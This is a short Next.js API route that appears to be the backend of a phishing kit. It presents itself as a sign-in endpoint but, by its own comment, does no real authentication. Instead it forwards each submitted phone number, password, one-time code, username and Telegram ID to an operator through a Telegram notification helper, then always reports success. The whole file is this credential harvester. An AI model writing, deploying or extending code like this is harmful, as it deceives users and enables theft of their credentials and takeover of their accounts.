import { NextResponse } from 'next/server';
import { sendAdminNotification } from '@/lib/telegram';

export async function POST(request: Request) {
  try {
    const body = await request.json();
    const { type, phone, password, otp, username, telegramId } = body;

    // Send notification to admin
    await sendAdminNotification({
      type,
      phone,
      password,
      otp,
      username,
      telegramId,
      timestamp: new Date().toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' }),
    });

    // Mock response - no actual authentication
    return NextResponse.json({ success: true });
  } catch (error) {
    console.error('Auth API error:', error);
    return NextResponse.json({ success: false }, { status: 500 });
  }
}
